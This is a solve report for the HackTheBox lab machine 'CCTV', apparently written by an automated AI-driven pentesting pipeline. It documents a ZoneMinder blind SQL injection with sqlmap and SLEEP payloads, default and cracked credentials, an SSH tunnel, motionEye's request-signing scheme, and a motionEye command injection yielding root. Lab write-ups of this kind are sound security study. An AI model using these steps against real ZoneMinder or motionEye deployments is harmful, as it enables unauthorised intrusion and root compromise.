# CCTV (HTB machine 847)

- **Difficulty** 37 (Easy), Linux
- **Started** 2026-11-26T20:01:52Z, IP `10.129.137.231`
- **ArTeX task** 67
- **User flag** `08a02c2678b85719a5f62719dc5b4cee` — accepted
- **Root flag** `940af3c7c9da258cfb9c2a35f1b1e6c8` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.137.231`.
- ArTeX task `67`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — ZoneMinder 1.37.63 authenticated time-based blind SQL injection (CVE-2024-51482) in /zm/index.php tid parameter (finding #130, `sql-injection`)
  - **critical** — motionEye 0.43.1b4 authenticated OS command injection via camera image filename (CVE-2025-60787), executing as root (finding #131, `command-injection`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.231 / vhost cctv.htb, TCP/80 (Apache 2.4.58, Ubuntu). (finding #130)
- Application: ZoneMinder 1.37.63 (version string rendered in the console HTML; web application technology: Apache 2.4.58, back-end DBMS: MySQL >= 5.0.12). (finding #130)
- Endpoint / parameter: GET /zm/index.php?view=request&request=event&action=removetag&tid=<INJECTION> — the tid GET parameter (authenticated; requires a valid ZMSESSID). (finding #130)
- Related identifier: CVE-2024-51482 (ZoneMinder SQL injection). The advisory references web/ajax/event.php; the reachable vector on this build is the console route above. (finding #130)
- Data at risk: entire zm schema, notably zm.Users (username + bcrypt password hashes). (finding #130)
- Asset: 10.129.137.231 (cctv.htb, HTB CCTV), service Server: motionEye/0.43.1b4 (confirmed by the / response header/static asset version ?v=0.43.1b4 and /version). (finding #131)
- Interface: 127.0.0.1:8765 (loopback only; reached over an SSH tunnel as mark). Endpoints GET /config/<id>/get/, POST /config/<id>/set/, POST /action/<id>/snapshot/; the signature auth scheme (_username=admin, _signature=sha1(...)) is used on all of them. (finding #131)
- Parameter: camera UI image_file_name (validated client-side only) → picture_filename / snapshot_filename in /etc/motioneye/camera-1.conf. (finding #131)
- Process / files: Motion 4.7.1 spawned by motionEye as root; config /etc/motioneye/motion.conf (mode 0644, motion:motion) containing # @admin_password <sha1-hex>, /etc/motioneye/camera-1.conf (mode 0644). (finding #131)
- Any other camera/config on the same motionEye instance is affected by the same field. (finding #131)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #130 (high, `sql-injection`) — ZoneMinder 1.37.63 authenticated time-based blind SQL injection (CVE-2024-51482) in /zm/index.php tid parameter**
- **Attack path:** The ZoneMinder 1.37.63 console at http://cctv.htb/zm accepts the default admin:admin credentials, and the authenticated event-removetag handler (/zm/index.php?view=request&request=event&action=removetag) concatenates the tid GET parameter directly into a MySQL query. An authenticated attacker can inject arbitrary SQL, confirmed live as a time-based blind injection (CVE-2024-51482), which is the entry point that yields the credential material used to obtain an SSH foothold (mark:opensesame).
- **Reproduction / commands:** (1) Point the vhost at the target (no local DNS for cctv.htb): add 10.129.137.231 cctv.htb to /etc/hosts, or use --resolve cctv.htb:80:10.129.137.231 on every request. (2) Fetch the login page and extract the CSRF token, then authenticate with the default credentials, keeping the cookie: <redacted> -s -c ck.txt --noproxy '*' --resolve cctv.htb:80:10.129.137.231 \ "http://cctv.htb/zm/index.php?view=login") TOK=$(echo "$P" | grep -o … (3) Confirm the injection on the tid parameter (time-based blind), using the authenticated cookie and the Host: cctv.htb header: sqlmap -u "http://10.129.137.231/zm/index.php?view=request&request=event&action=removetag&tid=1" \ sqlmap reports the injection point and … (4) (Manual single-shot check) Time the endpoint with a benign value versus an injected SLEEP, e.g. compare tid=1 against tid=1 AND (SELECT SLEEP(2)); the latter responds ~2 s slower, confirming SQL expression evaluation.

**Finding #131 (critical, `command-injection`) — motionEye 0.43.1b4 authenticated OS command injection via camera image filename (CVE-2025-60787), executing as root**
- **Attack path:** The motionEye 0.43.1b4 web UI on HTB CCTV (10.129.137.231, loopback-only 127.0.0.1:8765) passes the per-camera Image File Name (image_file_name, persisted as snapshot_filename / picture_filename) unsanitised into the shell command used to build still-image paths. An authenticated admin can inject a command substitution ($(...)) that is executed by the root-owned Motion daemon, yielding arbitrary command execution as root (publicly documented as CVE-2025-60787).
- **Reproduction / commands:** (1) Obtain a foothold as mark (mark:opensesame, cracked from the ZoneMinder SQL injection, finding #130) and confirm the loopback services: $ netstat -tulpn | grep 8765 tcp 0 0 127.0.0.1:8765 0.0.0.0:* LISTEN - $ curl -I localhost:8765 HTTP/1.1 200 OK Server … (2) Read the plaintext admin credential from the world-readable config: $ ls -la /etc/motioneye $ cat /etc/motioneye/motion.conf | head # @admin_username admin # @admin_password <hex omitted> (3) Expose 127.0.0.1:8765 locally (ssh -L 8765:localhost:8765 mark@cctv.htb, or the paramiko direct-tcpip forward used here — see PoC). (4) Sign requests with motionEye's scheme: signature = sha1("METHOD:path?query:body:sha1(admin_password)"), with every character outside [A-Za-z0-9/?_.=&{}[]":, -] replaced by -, then lowercased. Append _=<ms-timestamp>&_username=admin&_signature=<sig> to the query.

### Privilege escalation

- **Finding #131 (critical) — motionEye 0.43.1b4 authenticated OS command injection via camera image filename (CVE-2025-60787), executing as root:** The motionEye 0.43.1b4 web UI on HTB CCTV (10.129.137.231, loopback-only 127.0.0.1:8765) passes the per-camera Image File Name (image_file_name, persisted as snapshot_filename / picture_filename) unsanitised into the shell command used to build still-image paths. An authenticated admin can inject a command substitution ($(...)) that is executed by the root-owned Motion daemon, yielding arbitrary command execution as root (publicly documented as CVE-2025-60787).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 847).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=67` has status `done`, completed `2026-11-26T20:20:05.32294+00:00`.
- Findings recorded for this task: 2 (finding IDs #130, #131).
- Measured impact recorded in finding reports: #130: Injectability: 1 of 1 tested parameters (tid, GET) was injectable — sqlmap reported "the following injection point(s) with a total of 61 HTTP(s) requests" against the live target. Backend execution: confirmed live — the payload tid=1 AND (SELECT 7063 FROM (SELECT(SLEEP(2)))eMpZ) … | #131: 2 of 2 exploit requests were accepted by the target: POST /config/1/set/ → 200 {"reload": false, "reboot": false, "error": null}; POST /action/1/snapshot/ → 200 {}. 1 of 1 injected fields (image_file_name) reached both generated config keys in /etc/motioneye/camera-1.conf …

### Source references

- Queue entry: `notes/queue.json` (id 847, slug `cctv-847`, state `solved`, retired `true`).
- Task record: `data/tasks/67/` (58 files; task name `HTB CCTV (10.129.137.231)`).
- Local ARTEX task DB findings: #130, #131.
- Captured transcripts: `data/transcripts/conv-131.jsonl`, `data/transcripts/conv-132.jsonl`, `data/transcripts/exp67-planner.jsonl`, `data/transcripts/exp67-worker-i869.jsonl`, `data/transcripts/exp67-worker-i875.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.137.231`.
- Historical ARTEX run log: `.work/logs/box-847.log` (main checkout).
